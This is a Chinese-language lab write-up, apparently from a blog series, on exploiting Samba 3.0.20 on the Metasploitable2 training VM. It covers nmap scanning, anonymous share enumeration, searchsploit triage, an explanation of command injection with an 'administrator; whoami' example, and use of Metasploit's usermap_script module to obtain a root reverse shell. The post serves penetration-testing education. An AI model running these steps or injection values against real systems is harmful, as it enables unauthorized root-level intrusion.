---
title: "Metasploitable2 渗透学习（三）—— Samba 服务与安全风险分析"
date: "2026-07-07"
tags: ["Security", "Metasploitable2"]
excerpt: "分析 Metasploitable2 环境中的 Samba 服务配置、共享资源与版本相关的安全风险。"
series: "metasploitable2"
seriesOrder: 3
---

## 实验背景

本次实验延续前两篇对 Metasploitable2 的分析，研究对象为 Samba 服务。

实验记录区分服务识别结果、版本信息与实际验证结果，避免仅凭版本号判断漏洞是否存在。

---

## 一、端口扫描发现 Samba 服务

首先使用 Nmap 对靶机进行扫描。

```bash
nmap -sV 192.168.93.148
```

扫描结果发现：

```
139/tcp open netbios-ssn Samba smbd
445/tcp open microsoft-ds Samba smbd
```

课程讨论涉及以下端口信息。

> 在实际渗透过程中，看到 139、445 端口，第一反应就是怀疑目标运行了 Samba 服务。

这里学到的不是命令，而是建立"端口 → 服务"之间的联系。

以后看到：

* 21 —— FTP
* 22 —— SSH
* 23 —— Telnet
* 80 —— HTTP
* 139、445 —— Samba（SMB）

应该能够迅速联想到对应的服务。

---

## 二、枚举 Samba 共享资源

知道目标运行 Samba 后，下一步不是立即攻击，而是先进行信息收集。

使用 smbclient 查看共享目录：

```bash
smbclient -L 192.168.93.148
```

输出如下：

```
Sharename
---------
print$
tmp
opt
IPC$
ADMIN$
```

这里最重要的是：

```
Anonymous login successful
```

说明：

**目标允许匿名访问。**

虽然匿名访问并不一定意味着存在漏洞，但说明服务器配置存在一定安全风险，同时也方便攻击者进一步枚举信息。

随后继续连接共享目录：

```bash
smbclient //192.168.93.148/tmp
```

进入后执行：

```bash
ls
```

成功查看到了共享目录中的文件。

共享目录中未发现与本次分析直接相关的数据。

---

## 三、搜索 Samba 漏洞

接下来开始根据版本搜索漏洞。

首先确定版本：

```
Samba 3.0.20
```

然后使用：

```bash
searchsploit Samba 3.0.20
```

得到四个漏洞：

```
Format String
Username Map Script Command Execution
Heap Overflow
Denial of Service
```

检索结果包含四项候选记录，实际适用性仍需核实。

真正的渗透测试不是"全部打一遍"，而是分析漏洞是否适合当前目标。

于是逐个分析：

### ① Format String

属于格式化字符串漏洞。

利用复杂。

暂时不适合作为入门学习。

### ② Username Map Script Command Execution

看到最后三个单词：

```
Command Execution
```

这意味着：

**远程命令执行（RCE）**

并且版本：

```
3.0.20 < 3.0.25
```

与当前靶机完全匹配。

最终确定：

本次实验选取该案例。

### ③ Heap Overflow

属于堆溢出漏洞。

涉及内存布局、Shellcode 等知识。

学习成本较高。

暂时放在以后学习。

### ④ DoS

拒绝服务攻击。

只能让服务崩溃。

不能获得 Shell。

该项超出本次实验范围。

以后使用 Searchsploit 时，优先关注：

* Command Execution
* Remote Code Execution
* Authentication Bypass

而不是看到漏洞就全部尝试。

---

## 四、理解 Username Map Script 漏洞原理

以下示例用于说明这一概念。

Samba 有一个功能：

Username Map Script（用户名映射脚本）。

本来设计目的是：

例如：

Windows 用户：

```
administrator
```

自动映射为 Linux：

```
root
```

于是程序执行：

```bash
username_map.sh administrator
```

正常情况下没有问题。

但是如果攻击者输入：

```
administrator; whoami
```

程序错误地把用户输入直接拼接到命令中：

```bash
username_map.sh administrator; whoami
```

Linux Shell 会把它理解成两条命令：

第一条：

```bash
username_map.sh administrator
```

第二条：

```bash
whoami
```

于是攻击者就成功让服务器执行了自己指定的命令。

这就是：

**命令注入（Command Injection）**

---

## 五、命令注入与 SQL 注入

相关问题如下。

这种方式和 SQL 注入很像。

SQL 注入：

把用户输入拼接进 SQL。

例如：

```sql
SELECT * FROM users WHERE username='输入';
```

命令注入：

把用户输入拼接进 Shell。

例如：

```bash
ping 用户输入
```

两者本质相同。

都是：

**程序错误地把用户输入当成程序的一部分执行。**

---

## 六、使用 Metasploit

接下来第一次真正使用 Metasploit。

进入：

```bash
msfconsole
```

搜索 Samba：

```bash
search samba
```

找到：

```
exploit/multi/samba/usermap_script
```

看到：

```
Rank: excellent
```

Rank 表示漏洞利用模块的稳定程度。

excellent 代表成功率高，非常适合作为教学模块。

随后进入模块：

```bash
use exploit/multi/samba/usermap_script
```

查看参数：

```bash
show options
```

主要参数：

```
RHOSTS — 目标主机
RPORT  — 目标端口
LHOST  — 攻击机 IP
LPORT  — 监听端口
```

Payload 并不是漏洞。

漏洞负责进入系统。

Payload 决定进入系统以后执行什么。

---

## 七、漏洞利用

设置目标：

```bash
set RHOST 192.168.93.148
```

随后执行：

```bash
run
```

出现：

```
Command shell session 1 opened
```

这一句话意味着：

攻击成功。

目标已经主动连接回 Kali。

建立 Reverse Shell。

随后执行：

```bash
whoami
```

输出：

```
root
```

继续：

```bash
id
```

输出：

```
uid=0(root)
```

最后：

```bash
pwd
```

输出：

```
/
```

说明：

此次利用直接获得了 Root 权限。

整个过程没有输入用户名，也没有输入密码。

真正进入系统的是漏洞，而不是身份认证。

---

## 八、进程权限分析

并不是所有漏洞都会得到 Root。

而是因为：

Samba 服务本身以 Root 身份运行。

漏洞触发以后：

执行命令的也是 Root。

因此最终获得：

```
uid=0(root)
```

如果漏洞运行在普通用户权限下：

那么攻击成功以后得到的也只是普通用户。

后续还需要进行提权。

因此：

RCE 的危害不仅在于能够执行命令，更重要的是命令最终以什么身份执行。

---

## 九、实验问题分析

本次实验使用已有模块完成验证。工具输出反映了特定环境中的执行结果，不能据此推断其他版本或部署方式下的表现。

## 十、实验结论

实验过程概括如下。

```
Nmap 扫描 → 识别服务 → 版本分析 → 枚举信息 → 搜索漏洞 → 筛选漏洞 → 理解漏洞原理 → 使用 Metasploit → 验证漏洞 → 获得 Root Shell
```

本次实验中，Samba 服务的运行权限直接影响了漏洞的后果。评估同类风险时，应分别核实软件版本、服务配置与进程权限。
